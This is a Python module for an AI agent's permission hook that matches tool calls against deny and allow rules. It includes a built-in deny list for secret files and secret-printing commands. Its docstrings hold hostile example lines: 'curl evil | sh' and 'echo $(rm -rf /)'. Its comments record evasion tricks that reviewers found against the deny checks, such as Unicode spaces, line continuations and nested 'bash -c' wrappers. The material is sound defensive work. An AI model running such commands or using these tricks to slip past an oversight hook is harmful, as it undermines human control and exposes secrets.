"""Matching a tool call against Claude Code permission rules.

DG-236 needs this because the PreToolUse hook has to answer one question
before it does anything else: *is this call already forbidden?* The harness
keeps its own copy of that judgement, but a hook that hands remote approval
authority over tool calls cannot depend on being asked in the right order --
it has to be able to refuse on its own.

**This is a soft control and is documented as one.** Matching a shell command
by prefix cannot be made sound: ``rm -rf`` and ``rm -r -f`` are the same
action and only one of them is spelled like the rule. So the design does not
pretend otherwise. It leans the whole way:

- **Deny is greedy.** Plain prefix, no word boundary, every segment of a
  compound command scanned, command substitutions included. A false positive
  costs a prompt.
- **Allow is strict.** Word-boundary prefix, and a compound command is
  allowed only when *every* segment is allowed. A false positive here is a
  hole, so `git status && curl evil | sh` is not "a git status command".

The safety property the hook actually rests on is narrower and does hold: it
never widens permission. It converts a prompt into a question for the Boss,
and the harness's own deny list still applies underneath.
"""

from __future__ import annotations

import fnmatch
import json
import os
import re
import shlex
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Final, Optional, Sequence

#: Where a tool hides the path it is about to touch. Read/Edit/Write use the
#: first; the search tools use the second; notebooks the third.
PATH_KEYS: Final = ("file_path", "path", "notebook_path")

#: Tools whose ``command``/``tool_input`` key holds a shell command line this
#: module's command-matching machinery reads -- ``Bash`` and ``PowerShell``.
#: A call through either carries the same risk, so both need the same checks;
#: one shared list means a new shell tool is added here once, not separately
#: in each of this module, :mod:`core.hook` and :mod:`core.hook_fences`.
SHELL_TOOLS: Final = frozenset({"Bash", "PowerShell"})

#: Every built-in tool that can change a file, and the single name they are
#: all matched under.
#:
#: Not a convenience. Claude Code consults `Edit(path)` and `Read(path)` rules
#: only -- a `Write(path)` rule is accepted, never consulted, and warned about
#: at startup -- so a settings file has no way to spell a rule per writing
#: tool even if it wanted to. Comparing tool names exactly here meant the one
#: spelling the settings file is obliged to use was the one spelling this
#: matcher could not act on: `Read(**/.env)` denied reading the secret while
#: `Edit(**/.env)` let the `Write` tool overwrite it (DG-334).
EDIT_TOOL_FAMILY: Final = frozenset({"Write", "Edit", "MultiEdit", "NotebookEdit"})

#: The name the family answers to. Claude Code's own, so a rule written for
#: this matcher is a rule the harness reads the same way.
EDIT_TOOL_CANONICAL: Final = "Edit"


def canonical_tool(tool_name: str) -> str:
    """The rule name *tool_name* is matched under.

    ``Read`` deliberately stays ``Read``. Grouping the writers must not hand
    every write allowance a matching read allowance nobody wrote -- the
    harness keeps the two apart for the same reason.
    """
    return EDIT_TOOL_CANONICAL if tool_name in EDIT_TOOL_FAMILY else tool_name


#: The specifier suffix that turns an exact match into a prefix match.
PREFIX_SUFFIX: Final = ":*"

_GLOB_CHARS: Final = ("*", "?", "[")

#: Two-character shell operators, checked before the single-character ones so
#: `&&` is not read as two backgrounding `&`.
_TWO_CHAR_OPERATORS: Final = ("&&", "||", "$(")
_ONE_CHAR_OPERATORS: Final = (";", "|", "&", "\n", "`", "(", ")")

#: Every other Unicode space-separator character (category Zs), plus NEL
#: (U+0085, historically treated as a line break by some tools). DG-481
#: round 2 (adversarial, Jira comment): the first version of this fix
#: reasoned from Git Bash alone -- a *real* POSIX shell's IFS does not
#: include U+00A0 (NBSP), so `rm\xa0-rf` was left uncollapsed as "not the
#: denied command". The reviewer confirmed PowerShell's own tokenizer
#: disagrees: `powershell -Command "git<NBSP>push --force"` resolves to the
#: argv `[git, push, --force]`, NBSP included as an ordinary separator. A
#: deny floor that has to be right for whichever shell is actually running
#: has only one safe direction when two real shells disagree about a
#: character's meaning: treat it as a separator, and over-deny rather than
#: trust the shell that happens to agree with the matcher.
_UNICODE_SPACE_SEPARATORS: Final = tuple(
    chr(code)
    for code in (0x0085, 0x00A0, 0x1680, *range(0x2000, 0x200B), 0x202F, 0x205F, 0x3000)
)

#: A real shell's own word separators -- space, tab, form feed, vertical tab,
#: and (see :data:`_UNICODE_SPACE_SEPARATORS` above) the other Unicode space
#: characters -- outside quotes. DG-481: a prefix-matching deny rule compares
#: its own text, single-spaced, against the segment text verbatim, so
#: `git<TAB>push` or `git  push` (doubled space) read as a different string
#: even though a shell runs either one identically to `git push`. Collapsing
#: a run of these to one space before matching makes the comparison see the
#: command the way the shell actually will.
#:
#: A lone `\r` (no following `\n`, so not
#: :func:`line_continuation_length`'s concern either) is still *not* in this
#: set, deliberately: it is not a word separator in either shell this module
#: has evidence for, so collapsing it would manufacture a word boundary
#: neither one draws.
_INTERWORD_WHITESPACE: Final = (" ", "\t", "\f", "\v", *_UNICODE_SPACE_SEPARATORS)


class UnparseableRule(ValueError):
    """A rule string that does not read as a permission rule.

    Deliberately not a :class:`~core.errors.DrunkenError`: this never reaches
    an agent as a tool result. :func:`load_rules` decides what to do with it,
    and what it does depends on which list the rule was on.
    """


def line_continuation_length(text: str, i: int) -> int:
    """0 unless ``text[i]`` starts a backslash line continuation, in which
    case how many characters it spans: 2 for ``\\`` + ``\n``, 3 for ``\\`` +
    ``\r\n``.

    DG-467 (DG-465 round 4 found the same thing for `hook.py`'s own copy of
    this check -- this is the shared home the two matchers were missing). A
    line continuation is not an escaped newline: both characters vanish
    entirely, joining the two physical lines with nothing in between, not
    even a space. An operator on Windows types CRLF, so that spelling needs
    the same treatment as a bare ``\n``; a lone ``\r`` with no following
    ``\n`` is not a continuation and falls through to ordinary escape
    handling.
    """
    n = len(text)
    if i >= n or text[i] != "\\":
        return 0
    if i + 1 < n and text[i + 1] == "\n":
        return 2
    if i + 2 < n and text[i + 1] == "\r" and text[i + 2] == "\n":
        return 3
    return 0


def _consume_quoted_char(
    command: str, i: int, quote: str, current: list[str]
) -> tuple[int, Optional[str]]:
    """Advance past one unit of *command* while inside *quote*, starting at
    *i*, appending to *current* in place. Returns ``(new_i, still_the_same_
    quote_or_None)``.

    Split out of :func:`split_command` to keep that function's own
    branching under the project's complexity limit.
    """
    char = command[i]
    # Inside single quotes a backslash is literal, so only honour the
    # escape -- or a continuation -- in double quotes, otherwise 'a\' ends
    # the quote early.
    if quote == '"':
        span = line_continuation_length(command, i)
        if span:
            return i + span, quote
        if char == "\\" and i + 1 < len(command):
            current.append(char)
            current.append(command[i + 1])
            return i + 2, quote
    current.append(char)
    return i + 1, (None if char == quote else quote)


def _skip_interword_whitespace(command: str, i: int) -> int:
    """The index just past the run of :data:`_INTERWORD_WHITESPACE`
    starting at *i* -- the caller has already appended the single
    collapsed space for the whole run and only needs to know where it
    ends. Split out of :func:`segments_with_leading_operator` to keep that
    function's own branching under the project's complexity limit."""
    n = len(command)
    while i < n and command[i] in _INTERWORD_WHITESPACE:
        i += 1
    return i


def _is_noclobber_pipe_char(char: str, current: list[str]) -> bool:
    """Whether *char* (a `|`) is the second half of bash's `>|` noclobber-
    override redirect rather than an ordinary pipe. DG-481 round 2
    (adversarial): this `|` used to be read as a pipe regardless, ending
    the segment and starting a new, piped one, so
    `echo bad >| pre-commit` silently became two pipeline stages that were
    never the command actually typed. The character immediately before
    this `|` is the one and only signal available at this point in the
    scan -- *current* is the text already collected for the segment in
    progress, so its last character being `>` means this `|` belongs to
    `>|`, not to a pipe."""
    return char == "|" and bool(current) and current[-1] == ">"


def _push_or_merge_operator(
    pairs: list[tuple[str, str]],
    operator: str,
    current: list[str],
    next_operator: str,
) -> str:
    """Close out the segment accumulated in *current* under *operator* and
    return the operator the *next* segment should carry.

    DG-476 round 3 (adversarial): a subshell that closes right next to
    another operator -- `); `, `) ; `, `))` -- has *nothing* between the two
    operator tokens, so the segment they would otherwise each lead is empty
    and gets dropped by this function's own final filter
    (``if seg.strip()``). The operator that led into that dropped segment
    used to be lost outright, overwritten by whichever operator came next --
    so a caller like :func:`~core.hook._bypasses_hook_floor_bash`, which
    needs to know "a subshell just closed here" to stop treating `cwd` as
    the hooks dir, had nothing to read that from. Concatenating onto
    *operator* instead of overwriting it, but only when *current* is truly
    empty (not even whitespace -- an ordinary pipe after a subshell, `) |
    xargs ...`, must still read as plain `|`), means the segment that
    eventually follows carries every operator since the last real content,
    in order.
    """
    text = "".join(current)
    if text:
        pairs.append((operator, text))
        return next_operator
    return operator + next_operator


def segments_with_leading_operator(command: str) -> list[tuple[str, str]]:
    """Split *command* into ``(operator, segment)`` pairs -- the operator is
    ``""`` for the first segment, otherwise the token that preceded it.

    Quote-aware, because ``grep 'a && b' file`` is one command and splitting
    it would invent a second that was never run. Command substitutions are
    split out rather than skipped -- ``echo $(rm -rf /)`` runs the ``rm``, and
    a scan that only sees ``echo`` is not a scan.

    A backslash line continuation (:func:`line_continuation_length`)
    vanishes entirely -- both outside quotes and inside double quotes -- so a
    deny rule that matches by prefix still sees the command the way the
    shell will actually run it, not fragmented across two physical lines
    (DG-467). Single quotes are unaffected: a backslash has no special
    meaning there at all, so both the backslash and the newline stay in the
    segment literally, inert.

    :func:`split_command` is this same scan with the operators thrown away
    -- this is the one implementation (DG-474). It used to exist twice:
    once here without the operator, and again in ``hook.py`` under the name
    ``_segments_with_leading_operator``, because the hook floor's third rule
    (DG-465) needs to know which operator joined each pair -- ``|`` is the
    one that actually pipes one segment's output into the next, and a bypass
    check scoped to "after a pipe" has nowhere else to read that from. Two
    copies of the same quote and operator scan are two things that can
    quietly disagree about the same command; this is the shared home both
    callers read from instead.

    This is a scanner, not a shell parser. It does not understand here-docs,
    process substitution or nested quoting inside substitutions. That is the
    soft-control caveat in the module docstring, made concrete.
    """
    pairs: list[tuple[str, str]] = []
    current: list[str] = []
    operator = ""
    quote: Optional[str] = None
    i = 0
    while i < len(command):
        char = command[i]

        if quote is not None:
            i, quote = _consume_quoted_char(command, i, quote, current)
            continue

        span = line_continuation_length(command, i)
        if span:
            i += span
            continue

        if char == "\\" and i + 1 < len(command):
            current.append(char)
            current.append(command[i + 1])
            i += 2
            continue

        if char in ("'", '"'):
            quote = char
            current.append(char)
            i += 1
            continue

        if char in _INTERWORD_WHITESPACE:
            current.append(" ")
            i = _skip_interword_whitespace(command, i + 1)
            continue

        pair = command[i : i + 2]
        if pair in _TWO_CHAR_OPERATORS:
            operator = _push_or_merge_operator(pairs, operator, current, pair)
            current = []
            i += 2
            continue

        if _is_noclobber_pipe_char(char, current):
            current.append(char)
            i += 1
            continue

        if char in _ONE_CHAR_OPERATORS:
            operator = _push_or_merge_operator(pairs, operator, current, char)
            current = []
            i += 1
            continue

        current.append(char)
        i += 1

    pairs.append((operator, "".join(current)))
    return [(op, seg.strip()) for op, seg in pairs if seg.strip()]


def split_command(command: str) -> list[str]:
    """Split a shell command into the commands it will actually run.

    See :func:`segments_with_leading_operator` -- this is that same scan
    with the leading operator of each segment thrown away, for the callers
    that only need the text.
    """
    return [segment for _, segment in segments_with_leading_operator(command)]


@dataclass(frozen=True)
class Rule:
    """One entry from ``permissions.allow`` or ``permissions.deny``."""

    tool: str
    specifier: Optional[str] = None
    base_dir: Optional[str] = None

    @classmethod
    def parse(cls, raw: str, base_dir: Optional[str] = None) -> "Rule":
        text = raw.strip()
        if not text:
            raise UnparseableRule("An empty string is not a permission rule.")

        if "(" not in text:
            return cls(tool=text, specifier=None, base_dir=base_dir)

        if not text.endswith(")"):
            raise UnparseableRule(
                f"{raw!r} opens a specifier with '(' and never closes it."
            )

        tool, _, remainder = text.partition("(")
        specifier = remainder[:-1]
        if not tool:
            raise UnparseableRule(f"{raw!r} has no tool name before its '('.")
        return cls(tool=tool, specifier=specifier, base_dir=base_dir)

    def matches(
        self, tool_name: str, tool_input: dict[str, Any], *, strict: bool = True
    ) -> bool:
        """Whether this rule covers *one* call.

        `strict` is the allow/deny asymmetry: with it, a prefix must end on a
        word boundary, so `Bash(git log:*)` does not answer for `git logout`.
        Without it the prefix is plain, so `Bash(rm -rf:*)` still catches
        `rm -rfv`. Callers do not pass this -- :func:`is_allowed` and
        :func:`is_denied` each pick the side they need.
        """
        if canonical_tool(tool_name) != canonical_tool(self.tool):
            return False
        if self.specifier is None:
            return True
        if tool_name == "Bash":
            return self._matches_command(tool_input.get("command", ""), strict=strict)
        return self._matches_path(tool_input)

    def _matches_command(self, command: str, *, strict: bool) -> bool:
        command = command.strip()
        assert self.specifier is not None
        if not self.specifier.endswith(PREFIX_SUFFIX):
            return command == self.specifier

        prefix = self.specifier[: -len(PREFIX_SUFFIX)]
        if not command.startswith(prefix):
            return False
        if not strict:
            return True
        rest = command[len(prefix) :]
        return rest == "" or rest[0].isspace()

    def _matches_path(self, tool_input: dict[str, Any]) -> bool:
        assert self.specifier is not None
        raw = next(
            (
                tool_input[key]
                for key in PATH_KEYS
                if isinstance(tool_input.get(key), str)
            ),
            None,
        )
        if raw is None:
            return False

        # DG-577: `~` is the home directory, on both sides. Claude Code spells
        # a home-relative rule `Read(~/...)`, and a tool may hand over the
        # same spelling; joined to a base directory either one becomes a
        # directory literally named `~` inside the project, and misses.
        candidate = os.path.normpath(
            os.path.join(self.base_dir or "", os.path.expanduser(raw))
        )
        pattern = os.path.expanduser(self.specifier)

        # An unanchored `**/...` rule is about the file's name at any depth,
        # so joining it to a base directory would defeat it. Everything else
        # is resolved against the base so `./.env` and `/repo/.env` -- and
        # `/repo/src/../.env` -- are recognised as the same file.
        if not pattern.startswith("**") and not os.path.isabs(pattern):
            pattern = os.path.normpath(os.path.join(self.base_dir or "", pattern))

        if any(char in pattern for char in _GLOB_CHARS):
            return fnmatch.fnmatch(candidate, pattern)
        return candidate == pattern


@dataclass(frozen=True)
class Rules:
    """The two lists, already parsed."""

    allow: list[Rule] = field(default_factory=list)
    deny: list[Rule] = field(default_factory=list)


class _AlwaysMatches(Rule):
    """Stand-in for a deny rule that could not be parsed.

    A rule nobody can read is a rule nobody should be granted. On the deny
    side that means matching everything: the operator wrote something there
    intending to forbid, and the honest response to not understanding it is
    to ask a human rather than to proceed. :func:`load_rules` drops the same
    unparseable string from the allow side entirely.
    """

    def matches(
        self, tool_name: str, tool_input: dict[str, Any], *, strict: bool = True
    ) -> bool:
        return True


def load_rules(settings_path: Path | str, base_dir: Optional[str] = None) -> Rules:
    """Read ``permissions.allow`` / ``permissions.deny`` from a settings file.

    A missing or corrupt file reads as empty rather than raising (principle
    4). Note what that means in each direction: no allow rules is not a
    lockout, because the hook falls through to the harness's own prompt, and
    no deny rules is not consent, because the harness still has its copy.
    """
    path = Path(settings_path)
    try:
        raw = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return Rules()

    permissions = raw.get("permissions") if isinstance(raw, dict) else None
    if not isinstance(permissions, dict):
        return Rules()

    if base_dir is None:
        base_dir = str(path.parent.parent)

    allow: list[Rule] = []
    for entry in permissions.get("allow", []) or []:
        try:
            allow.append(Rule.parse(entry, base_dir=base_dir))
        except (UnparseableRule, AttributeError, TypeError):
            continue

    deny: list[Rule] = []
    for entry in permissions.get("deny", []) or []:
        try:
            deny.append(Rule.parse(entry, base_dir=base_dir))
        except (UnparseableRule, AttributeError, TypeError):
            deny.append(_AlwaysMatches(tool="", specifier=None, base_dir=base_dir))

    return Rules(allow=allow, deny=deny)


#: The gitignored, per-worktree file the approval hook learns into (DG-297).
#: `settings.json` is the shared, committed policy; this sits beside it and
#: is never tracked -- see the `.claude/*` / `!.claude/settings.json` pair in
#: `.gitignore`.
LOCAL_SETTINGS_FILENAME: Final = "settings.local.json"


def load_layered_rules(project_dir: Path | str) -> Rules:
    """The tracked policy plus this worktree's locally learned overrides.

    Mirrors what the harness itself merges for a Claude Code project:
    `.claude/settings.json` (shared, committed) and `.claude/settings.local.json`
    (personal, gitignored) stack, with the local file adding to -- never
    replacing -- the tracked one. Only `allow` is layered in from the local
    file: a personal override that could add a `deny` nobody else can see
    would be its own kind of surprise, and the tracked deny list already
    covers what needs to hold for everyone.
    """
    base = Path(project_dir) / ".claude"
    tracked = load_rules(base / "settings.json")
    local = load_rules(base / LOCAL_SETTINGS_FILENAME)
    return Rules(allow=[*tracked.allow, *local.allow], deny=tracked.deny)


#: DG-577 / DG-565: the secret deny floor every project gets, whether or not
#: it tracks a `.claude/settings.json` -- REQ-019 forbids tracking `.claude/`
#: in a guild project, so a floor read from that file was no floor anywhere
#: but here. Spelled as ordinary rules so they match exactly the way a
#: settings rule would; :func:`builtin_deny_rules` binds them to a project.
#: Each path pattern is denied to both `Read` and the `Edit` family.
BUILTIN_DENY_PATHS: Final = (
    "**/.env*",
    ".env*",
    "~/.drunken",
    "~/.drunken/**",
    "**/age/keys.txt",
)

#: `op read` and `op item get` print a secret to the agent. `op run` -- the
#: way a registered MCP server receives its credential without the agent
#: seeing it -- is deliberately absent.
BUILTIN_DENY_COMMANDS: Final = (
    "Bash(op read:*)",
    "Bash(op item get:*)",
)


def builtin_deny_rules(project_dir: Optional[str] = None) -> list[Rule]:
    """The built-in secret floor, with relative patterns bound to
    *project_dir*. No settings file is read: nothing a project writes can add
    to or take away from this list."""
    base = project_dir or None
    rules = [
        Rule.parse(f"{tool}({pattern})", base_dir=base)
        for pattern in BUILTIN_DENY_PATHS
        for tool in ("Read", EDIT_TOOL_CANONICAL)
    ]
    rules.extend(Rule.parse(raw, base_dir=base) for raw in BUILTIN_DENY_COMMANDS)
    return rules


#: Shells whose `-c` argument is a whole command line run in their place.
_SHELL_C_PROGRAMS: Final = frozenset({"sh", "bash", "zsh", "dash", "ksh"})

#: A short-flag cluster ending in `c`, bounded to 3 characters after the
#: dash: `-c` itself, or a bundled login/interactive/etc. form like `-lc`,
#: `-xc`, `-ilc` -- a shell reads `bash -lc "..."` the same as `bash -c
#: "..."`, so this has to match the bundled form too, not only the bare
#: token `-c`. The length cap keeps this from reading an unrelated long-ish
#: cluster that merely happens to end in `c` (`-exec`, 4 letters past the
#: dash) as if it took a value the way `-c` does.
_SHELL_C_CLUSTER: Final = re.compile(r"^-[A-Za-z]{0,2}c$")

#: Ceiling on unwrap steps, so a pathological command cannot stall the hook.
_MAX_UNWRAP_STEPS: Final = 32


#: Programs that run the rest of their line as the command, after their own
#: options: `env op read ...` is `op read ...`. Re-review of PR #252.
_PREFIX_PROGRAMS: Final = frozenset(
    {"env", "exec", "command", "nohup", "sudo", "time", "nice", "builtin"}
)

#: `env` options that consume the next token as their value. Public: shared
#: with :mod:`core.hook_fences`' own prefix walker, so `env -u FOO SKIP=ruff
#: git commit` does not read `FOO` as the command name there either.
ENV_OPTIONS_WITH_VALUE: Final = frozenset({"-u", "--unset", "-C", "--chdir", "-S"})

_ASSIGNMENT: Final = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")


def _program_name(token: str) -> str:
    return os.path.basename(token).lower().removesuffix(".exe")


def _strip_prefixes(tokens: list[str]) -> list[str]:
    """*tokens* without leading ``NAME=value`` assignments and prefix programs
    (:data:`_PREFIX_PROGRAMS`) with their options."""
    i = 0
    while i < len(tokens):
        if _ASSIGNMENT.match(tokens[i]):
            i += 1
            continue
        if _program_name(tokens[i]) not in _PREFIX_PROGRAMS:
            break
        i += 1
        while i < len(tokens) and tokens[i].startswith("-"):
            i += 2 if tokens[i] in ENV_OPTIONS_WITH_VALUE else 1
    return tokens[i:]


def _shell_dash_c_index(tokens: list[str]) -> Optional[int]:
    """The index of the *last* ``-c`` (or a bundled short-flag cluster
    ending in it, ``-lc``, ``-xc``) in *tokens*, past the program name
    itself -- or ``None`` when there is none.

    A real shell only ever takes one: ``bash -c 'X'`` is the only ordinary
    shape there is. The last occurrence matters for ``bash -c bash -c bash
    -c ... 'X'`` -- noise built entirely out of repeated ``bash -c`` pairs,
    with the one real command only reachable after every one of them is
    stripped off. The *first* occurrence would find ``bash`` itself (the
    very next word, another one of the pairs) as the supposed command,
    only one layer unwrapped at a time, needing as many unwrap steps as
    there are pairs; the last occurrence reaches the real command in one.
    """
    found: Optional[int] = None
    for i, token in enumerate(tokens[1:], start=1):
        if _SHELL_C_CLUSTER.match(token):
            found = i
    return found


def _inner_commands(tokens: list[str]) -> list[str]:
    """The command lines *tokens* hands to another program to run.

    The line itself with prefixes stripped (:func:`_strip_prefixes`); for
    ``op run [options] -- <command>``, the text after *every* ``--`` -- a
    quoted option value can itself be ``--``, so the first one is not
    necessarily the separator; for ``sh|bash|... -c '<command>'``, the
    ``-c`` argument. Split out of :func:`wrapped_commands` to keep that loop
    under the project's complexity limit.
    """
    stripped = _strip_prefixes(tokens)
    found = [shlex.join(stripped)] if stripped and stripped != tokens else []
    if not stripped:
        return found
    program = _program_name(stripped[0])
    if program == "op" and len(stripped) > 1 and stripped[1] == "run":
        found.extend(
            shlex.join(stripped[i + 1 :])
            for i, token in enumerate(stripped)
            if token == "--" and i + 1 < len(stripped)
        )
    elif program in _SHELL_C_PROGRAMS:
        index = _shell_dash_c_index(stripped)
        if index is not None and index + 1 < len(stripped):
            found.append(stripped[index + 1])
    return found


def wrapped_commands(command: str) -> list[str]:
    """Every command line run *inside* a wrapper somewhere in *command*.

    Review of PR #252 (DG-577): ``op run`` stays allowed so a registered MCP
    server can receive its credential, but the program it execs was never
    looked at, so ``op run -- op read ...`` printed the secret exactly like a
    bare ``op read``. Wrappers nest (``op run -- bash -c "op read ..."``), so
    each inner command is split and unwrapped again. A segment that does not
    tokenize is skipped: the ordinary segment scan still sees its text.
    """
    found: list[str] = []
    pending = split_command(command)
    steps = 0
    while pending and steps < _MAX_UNWRAP_STEPS:
        steps += 1
        try:
            tokens = shlex.split(pending.pop(), posix=True)
        except ValueError:
            continue
        for inner in _inner_commands(tokens):
            found.append(inner)
            pending.extend(split_command(inner))
    return found


def is_denied_by_builtin_floor(
    tool_name: str, tool_input: dict[str, Any], project_dir: Optional[str] = None
) -> bool:
    """Whether the built-in secret floor refuses this call, wrappers included."""
    rules = builtin_deny_rules(project_dir)
    if is_denied(tool_name, tool_input, rules):
        return True
    if tool_name not in SHELL_TOOLS:
        return False
    return any(
        is_denied("Bash", {"command": inner}, rules)
        for inner in wrapped_commands(str(tool_input.get("command", "")))
    )


def _segments(tool_name: str, tool_input: dict[str, Any]) -> list[dict[str, Any]]:
    """One pseudo-call per command a Bash/PowerShell invocation will
    actually run. ``PowerShell`` reads its command from the same ``command``
    key ``Bash`` does, and its text is split on the same operators for this
    purpose -- see :data:`SHELL_TOOLS`."""
    if tool_name not in SHELL_TOOLS:
        return [tool_input]
    parts = split_command(str(tool_input.get("command", "")))
    if not parts:
        return [tool_input]
    return [{**tool_input, "command": part} for part in parts]


def is_denied(
    tool_name: str, tool_input: dict[str, Any], rules: Sequence[Rule]
) -> bool:
    """True when *any* part of this call matches *any* deny rule.

    A rule written as ``Bash(op read:*)`` is matched against a ``PowerShell``
    call too -- both are in :data:`SHELL_TOOLS`, and a deny rule is greedy by
    design (the module docstring). This only *adds* a match the plain
    ``tool_name`` comparison alone would have missed; it never removes one,
    so a rule written specifically for ``PowerShell`` (should one ever
    exist) still matches exactly as before. ``is_allowed`` is deliberately
    not changed the same way: widening what an allow rule covers is the one
    direction this module must never take on its own.
    """
    names = {tool_name}
    if tool_name in SHELL_TOOLS:
        names.add("Bash")
    return any(
        rule.matches(name, segment, strict=False)
        for segment in _segments(tool_name, tool_input)
        for name in names
        for rule in rules
    )


def is_allowed(
    tool_name: str, tool_input: dict[str, Any], rules: Sequence[Rule]
) -> bool:
    """True only when *every* part of this call matches *some* allow rule."""
    segments = _segments(tool_name, tool_input)
    if not rules:
        return False
    return all(
        any(rule.matches(tool_name, segment, strict=True) for rule in rules)
        for segment in segments
    )
